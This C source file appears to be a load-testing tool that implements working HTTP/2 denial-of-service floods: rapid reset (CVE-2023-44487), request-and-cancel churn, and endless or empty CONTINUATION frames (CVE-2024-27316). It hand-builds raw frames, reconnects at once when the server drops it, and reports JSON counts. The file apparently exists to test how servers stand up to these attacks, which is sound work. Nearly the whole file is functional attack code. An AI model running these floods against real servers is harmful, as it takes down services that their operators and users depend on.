/* What a client of HTTP/2 does to keep a server busy for nothing (choice 4636), for as long as it is told, while others
   ask the same server at a steady rate (`oha`). No library of HTTP/2 will do it, so the frames are written here.

       floods HOST:PORT resets|begun|heads|empty [options]

   resets   a request, and at once the frame that takes it back, over and over ("rapid reset", CVE-2023-44487). To the client
            none of them is open, so no limit on requests at once ever holds it; the server has begun on each
   begun    100 requests at once, each taken back when its answer begins, and another in its place
   heads    a request whose headers never end: CONTINUATION frames of 16 KB full of them, the last one never sent
            (CVE-2024-27316 and its like). What a server keeps of them is memory
   empty    the same with frames that hold nothing, so that a limit on the size of the headers is never reached

   Options:
     --conns N        connections (10)
     --threads T      threads of this program, each with connections of its own (1)
     --duration S     seconds (10)
     --path PATH      what is asked for (/page)

   Each connection sends as fast as the server takes it. One that the server closes is opened again at once, as whoever does this
   would; one it refuses, 10 ms later. The settings of the server and its pings are answered, but in the middle of headers,
   where no other frame may stand.

   It writes one line of JSON when it ends: the connections it opened, those the server closed and those it refused, the
   requests, the frames and the bytes the server took, the answers that began, and what the server gave as its reason (GOAWAY). Exit
   code 0, or 2 for a wrong use: whether the server stood is for others to say. Linux (epoll) and macOS (kqueue). */

#define _GNU_SOURCE
#define PROGRAM "floods"
#include <inttypes.h>
#include <pthread.h>
#include <signal.h>
/* Not all of what the programs here share is used by this one. */
#pragma GCC diagnostic ignored "-Wunused-function"
#include "client.h"

#define BATCH 65536
#define FRAME 9
#define AT_ONCE 100
#define HEADS_FRAME 16384
#define MOST_STREAM 0x7fffffffu
#define WINDOW 0x7fffffffu
#define MOST_CODES 14

enum { DATA, HEADERS, PRIORITY, RST_STREAM, SETTINGS, PUSH_PROMISE, PING, GOAWAY, WINDOW_UPDATE, CONTINUATION };
enum { END_STREAM = 1, ACK = 1, END_HEADERS = 4 };
enum { CANCEL = 8 };
static const char* const CODES[MOST_CODES] = {"NO_ERROR", "PROTOCOL_ERROR", "INTERNAL_ERROR", "FLOW_CONTROL_ERROR", "SETTINGS_TIMEOUT",
                                              "STREAM_CLOSED", "FRAME_SIZE_ERROR", "REFUSED_STREAM", "CANCEL", "COMPRESSION_ERROR",
                                              "CONNECT_ERROR", "ENHANCE_YOUR_CALM", "INADEQUATE_SECURITY", "HTTP_1_1_REQUIRED"};

enum { RESETS, BEGUN, HEADS, EMPTY };
static const char* const KINDS[] = {"resets", "begun", "heads", "empty"};
static int kind = -1, conns_n = 10, threads_n = 1;
static double duration = 10;
static const char* path = "/page";
/* The headers of the request, compressed, and a frame of CONTINUATION full of headers. */
static uint8_t request[512], more[FRAME + HEADS_FRAME];
static size_t request_size, more_size;

static void usage(const char* why) {
    fprintf(stderr, PROGRAM ": %s\nusage: floods HOST:PORT resets|begun|heads|empty [--conns N] [--threads T] [--duration S] [--path PATH]\n", why);
    exit(2);
}

typedef struct {
    int fd; /* -1 while it waits to be opened again */
    int index;
    bool connecting, wants_out, in_head;
    int64_t again_at;
    uint32_t next_stream;
    /* what goes out: `out_at` of `out_n` bytes are gone, `requests` and `frames` are counted when all of them are */
    uint8_t out[BATCH + 1024];
    size_t out_n, out_at;
    uint64_t requests, frames;
    /* what goes before the next requests: answers to the server's own frames */
    uint8_t* due;
    size_t due_n, due_most;
    /* the frame that comes: its head, and the first bytes of what it holds */
    uint8_t head[FRAME], held[8];
    size_t head_n, held_n, left;
    uint64_t data; /* bytes of answers since the server was last told there is room */
} conn;

typedef struct {
    int poll, conns_n;
    conn* conns;
    int64_t ends;
    uint8_t in[BATCH];
    uint64_t opened, closed, refused, requests, frames, bytes, answers, reasons[MOST_CODES + 1];
} worker;

/* ---- the frames */

static size_t put_frame(uint8_t* to, size_t size, int type, int flags, uint32_t stream) {
    const uint8_t head[FRAME] = {(uint8_t)(size >> 16), (uint8_t)(size >> 8), (uint8_t)size, (uint8_t)type, (uint8_t)flags,
                                 (uint8_t)(stream >> 24), (uint8_t)(stream >> 16), (uint8_t)(stream >> 8), (uint8_t)stream};
    memcpy(to, head, FRAME);
    return FRAME;
}

static size_t put_u32(uint8_t* to, uint32_t v) {
    const uint8_t bytes[4] = {(uint8_t)(v >> 24), (uint8_t)(v >> 16), (uint8_t)(v >> 8), (uint8_t)v};
    memcpy(to, bytes, 4);
    return 4;
}

static size_t put_reset(uint8_t* to, uint32_t stream) {
    size_t n = put_frame(to, 4, RST_STREAM, 0, stream);
    return n + put_u32(to + n, CANCEL);
}

static size_t put_request(uint8_t* to, uint32_t stream, int flags) {
    size_t n = put_frame(to, request_size, HEADERS, END_STREAM | flags, stream);
    memcpy(to + n, request, request_size);
    return n + request_size;
}

/* A string of HPACK (RFC 7541, 5.2) of fewer than 127 bytes, as it is. */
static size_t put_string(uint8_t* to, const char* s) {
    size_t n = strlen(s);
    if (n > 126) usage("--path is too long");
    to[0] = (uint8_t)n;
    memcpy(to + 1, s, n);
    return n + 1;
}

static void make_frames(const char* host) {
    /* `:method: GET` and `:scheme: http` are in the table every side has; `:path` and `:authority` are written out. */
    request[request_size++] = 0x82;
    request[request_size++] = 0x86;
    request[request_size++] = 0x04;
    request_size += put_string(request + request_size, path);
    request[request_size++] = 0x01;
    request_size += put_string(request + request_size, host);
    more_size = FRAME;
    if (kind == HEADS) {
        /* Whole headers of 128 bytes, each `x-flood-00` to `x-flood-99` with a value of 115, so that a server that reads each frame finds nothing wrong. */
        char name[16], value[116];
        memset(value, 'x', 115);
        value[115] = 0;
        for (int i = 0; more_size + 128 <= sizeof more; i++) {
            snprintf(name, sizeof name, "x-flood-%02d", i % 100);
            more[more_size++] = 0x00;
            more_size += put_string(more + more_size, name);
            more_size += put_string(more + more_size, value);
        }
    }
    put_frame(more, more_size - FRAME, CONTINUATION, 0, 1);
}

/* ---- a connection */

static void owe(conn* c, const uint8_t* bytes, size_t n) {
    if (c->due_n + n > c->due_most) {
        c->due_most = 2 * (c->due_n + n);
        c->due = realloc(c->due, c->due_most);
        if (!c->due) die("memory");
    }
    memcpy(c->due + c->due_n, bytes, n);
    c->due_n += n;
}

static void ask_another(conn* c) {
    uint8_t frame[FRAME + sizeof request];
    if (c->next_stream > MOST_STREAM) return;
    owe(c, frame, put_request(frame, c->next_stream, END_HEADERS));
    c->next_stream += 2;
    c->requests++;
    c->frames++;
}

static void open_conn(worker* w, conn* c) {
    c->fd = start_connecting(c->index);
    if (errno) {
        close(c->fd);
        c->fd = -1;
        c->again_at = now_ns() + 10000000;
        w->refused++;
        return;
    }
    c->connecting = c->wants_out = true;
    c->in_head = false;
    c->next_stream = 1;
    c->out_n = c->out_at = c->due_n = c->head_n = c->held_n = c->left = 0;
    c->requests = c->frames = c->data = 0;
    /* The preface; settings with all the room there is for an answer and no pushes; and as much for all of them together. */
    static const char preface[] = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";
    uint8_t hello[64];
    memcpy(hello, preface, 24);
    size_t n = 24;
    n += put_frame(hello + n, 12, SETTINGS, 0, 0);
    memcpy(hello + n, "\x00\x02\x00\x00\x00\x00\x00\x04", 8);
    n += 8;
    n += put_u32(hello + n, WINDOW);
    n += put_frame(hello + n, 4, WINDOW_UPDATE, 0, 0);
    n += put_u32(hello + n, WINDOW - 65535);
    owe(c, hello, n);
    if (kind == BEGUN)
        for (int i = 0; i < AT_ONCE; i++) ask_another(c);
    poll_add(w->poll, c->fd, c);
}

static void lose(worker* w, conn* c) {
    close(c->fd);
    c->fd = -1;
    if (c->connecting) {
        w->refused++;
        c->again_at = now_ns() + 10000000;
    } else {
        w->closed++;
        c->again_at = 0;
    }
}

/* The next bytes to go, or none when there is nothing to say. */
static void fill(conn* c) {
    c->out_n = c->out_at = 0;
    if (c->due_n > 0 && !c->in_head) {
        size_t n = c->due_n < BATCH ? c->due_n : BATCH;
        memcpy(c->out, c->due, n);
        memmove(c->due, c->due + n, c->due_n - n);
        c->due_n -= n;
        c->out_n = n;
        return;
    }
    if (kind == RESETS) {
        const size_t each = FRAME + request_size + FRAME + 4;
        while (c->out_n + each <= BATCH && c->next_stream <= MOST_STREAM) {
            c->out_n += put_request(c->out + c->out_n, c->next_stream, END_HEADERS);
            c->out_n += put_reset(c->out + c->out_n, c->next_stream);
            c->next_stream += 2;
            c->requests++;
            c->frames += 2;
        }
    } else if (kind == HEADS || kind == EMPTY) {
        if (!c->in_head) {
            c->out_n += put_request(c->out, 1, 0);
            c->in_head = true;
            c->requests++;
            c->frames++;
        }
        while (c->out_n + more_size <= BATCH) {
            memcpy(c->out + c->out_n, more, more_size);
            c->out_n += more_size;
            c->frames++;
        }
    }
}

static void do_send(worker* w, conn* c) {
    /* One batch at a time, so that every connection has its turn. */
    if (c->out_at == c->out_n) {
        fill(c);
        if (c->out_n == 0) {
            if (c->wants_out) poll_room(w->poll, c->fd, c, c->wants_out = false);
            return;
        }
    }
    ssize_t n = send(c->fd, c->out + c->out_at, c->out_n - c->out_at, MSG_NOSIGNAL);
    if (n < 0) {
        if (errno != EAGAIN && errno != EINTR) lose(w, c);
        return;
    }
    w->bytes += (uint64_t)n;
    c->out_at += (size_t)n;
    if (c->out_at == c->out_n) {
        w->requests += c->requests;
        w->frames += c->frames;
        c->requests = c->frames = 0;
    }
}

/* A frame of the server is whole: what it holds has gone by, but for its first eight bytes. */
static void took(worker* w, conn* c) {
    int type = c->head[3], flags = c->head[4];
    uint32_t stream = ((uint32_t)(c->head[5] & 0x7f) << 24) | ((uint32_t)c->head[6] << 16) | ((uint32_t)c->head[7] << 8) | c->head[8];
    uint8_t answer[64];
    if (type == SETTINGS && !(flags & ACK)) {
        owe(c, answer, put_frame(answer, 0, SETTINGS, ACK, 0));
    } else if (type == PING && !(flags & ACK)) {
        size_t n = put_frame(answer, 8, PING, ACK, 0);
        memcpy(answer + n, c->held, 8);
        owe(c, answer, n + 8);
    } else if (type == GOAWAY && c->held_n == 8) {
        uint32_t code = ((uint32_t)c->held[4] << 24) | ((uint32_t)c->held[5] << 16) | ((uint32_t)c->held[6] << 8) | c->held[7];
        w->reasons[code < MOST_CODES ? code : MOST_CODES]++;
    } else if (type == HEADERS) {
        w->answers++;
        if (kind == BEGUN) {
            owe(c, answer, put_reset(answer, stream));
            c->frames++;
            ask_another(c);
        }
    } else if (type == RST_STREAM && kind == BEGUN) {
        ask_another(c);
    } else if (type == DATA) {
        c->data += ((size_t)c->head[0] << 16) | ((size_t)c->head[1] << 8) | c->head[2];
        if (c->data > WINDOW / 4) {
            size_t n = put_frame(answer, 4, WINDOW_UPDATE, 0, 0);
            n += put_u32(answer + n, (uint32_t)c->data);
            owe(c, answer, n);
            c->data = 0;
        }
    }
    if (c->due_n > 0 && !c->in_head && !c->wants_out) poll_room(w->poll, c->fd, c, c->wants_out = true);
}

static void do_recv(worker* w, conn* c) {
    for (int turn = 0; turn < 8; turn++) {
        ssize_t n = recv(c->fd, w->in, sizeof w->in, 0);
        if (n < 0 && (errno == EAGAIN || errno == EINTR)) return;
        if (n <= 0) {
            lose(w, c);
            return;
        }
        for (size_t at = 0; at < (size_t)n;) {
            if (c->head_n < FRAME) {
                c->head[c->head_n++] = w->in[at++];
                if (c->head_n < FRAME) continue;
                c->left = ((size_t)c->head[0] << 16) | ((size_t)c->head[1] << 8) | c->head[2];
                c->held_n = 0;
            }
            size_t here = (size_t)n - at < c->left ? (size_t)n - at : c->left;
            for (size_t i = 0; i < here && c->held_n < sizeof c->held; i++) c->held[c->held_n++] = w->in[at + i];
            at += here;
            c->left -= here;
            if (c->left == 0) {
                took(w, c);
                c->head_n = 0;
            }
        }
    }
}

static void happened(void* worker_, void* conn_, bool in, bool out) {
    worker* w = worker_;
    conn* c = conn_;
    if (c->fd < 0) return;
    if (c->connecting) {
        if (connect_error(c->fd) != 0) {
            lose(w, c);
            return;
        }
        if (!out) return;
        c->connecting = false;
        w->opened++;
    }
    if (in) do_recv(w, c);
    if (out && c->fd >= 0) do_send(w, c);
}

static void* flood(void* worker_) {
    worker* w = worker_;
    for (int i = 0; i < w->conns_n; i++) open_conn(w, &w->conns[i]);
    for (int64_t now; (now = now_ns()) < w->ends;) {
        poll_wait(w->poll, 10000000, w, happened);
        for (int i = 0; i < w->conns_n; i++) {
            conn* c = &w->conns[i];
            /* A connection has 2^30 requests in it, and then another takes its place. */
            if (c->fd >= 0 && c->next_stream > MOST_STREAM && c->out_at == c->out_n) {
                close(c->fd);
                c->fd = -1;
                c->again_at = 0;
            }
            if (c->fd < 0 && c->again_at <= now) open_conn(w, c);
        }
    }
    for (int i = 0; i < w->conns_n; i++)
        if (w->conns[i].fd >= 0) close(w->conns[i].fd);
    return NULL;
}

int main(int argc, char** argv) {
    if (argc < 3) usage("what is flooded, and with what?");
    static char host[64];
    snprintf(host, sizeof host, "%s", argv[1]);
    find_target(argv[1]);
    for (int i = 0; i < (int)(sizeof KINDS / sizeof *KINDS); i++)
        if (strcmp(argv[2], KINDS[i]) == 0) kind = i;
    if (kind < 0) usage("no such flood");
    for (int i = 3; i < argc; i += 2) {
        const char *a = argv[i], *v = i + 1 < argc ? argv[i + 1] : NULL;
        if (strcmp(a, "--conns") == 0) conns_n = (int)number(v, a);
        else if (strcmp(a, "--threads") == 0) threads_n = (int)number(v, a);
        else if (strcmp(a, "--duration") == 0) duration = number(v, a);
        else if (strcmp(a, "--path") == 0 && v) path = v;
        else usage(a);
    }
    if (conns_n < 1 || threads_n < 1) usage("a number out of range");
    if (threads_n > conns_n) threads_n = conns_n;
    signal(SIGPIPE, SIG_IGN);
    allow_files(conns_n);
    make_frames(host);

    worker* workers = calloc((size_t)threads_n, sizeof *workers);
    pthread_t* threads = calloc((size_t)threads_n, sizeof *threads);
    conn* conns = calloc((size_t)conns_n, sizeof *conns);
    if (!workers || !threads || !conns) die("memory");
    int64_t began = now_ns();
    for (int t = 0, from = 0; t < threads_n; t++) {
        worker* w = &workers[t];
        w->poll = poll_new();
        w->conns = conns + from;
        w->conns_n = conns_n / threads_n + (t < conns_n % threads_n);
        w->ends = began + (int64_t)(duration * SECOND);
        for (int i = 0; i < w->conns_n; i++) w->conns[i].index = from + i;
        from += w->conns_n;
        if (pthread_create(&threads[t], NULL, flood, w) != 0) die("pthread_create");
    }
    worker all = {0};
    for (int t = 0; t < threads_n; t++) {
        pthread_join(threads[t], NULL);
        const worker* w = &workers[t];
        all.opened += w->opened;
        all.closed += w->closed;
        all.refused += w->refused;
        all.requests += w->requests;
        all.frames += w->frames;
        all.bytes += w->bytes;
        all.answers += w->answers;
        for (int i = 0; i <= MOST_CODES; i++) all.reasons[i] += w->reasons[i];
    }
    printf("{\"flood\":\"%s\",\"seconds\":%.2f,\"opened\":%" PRIu64 ",\"closed\":%" PRIu64 ",\"refused\":%" PRIu64 ",\"requests\":%" PRIu64 ",\"frames\":%" PRIu64
           ",\"bytes\":%" PRIu64 ",\"answers\":%" PRIu64 ",\"reasons\":{", KINDS[kind], (double)(now_ns() - began) / 1e9, all.opened, all.closed, all.refused,
           all.requests, all.frames, all.bytes, all.answers);
    const char* between = "";
    for (int i = 0; i <= MOST_CODES; i++)
        if (all.reasons[i]) {
            printf("%s\"%s\":%" PRIu64, between, i < MOST_CODES ? CODES[i] : "another", all.reasons[i]);
            between = ",";
        }
    printf("}}\n");
    return 0;
}
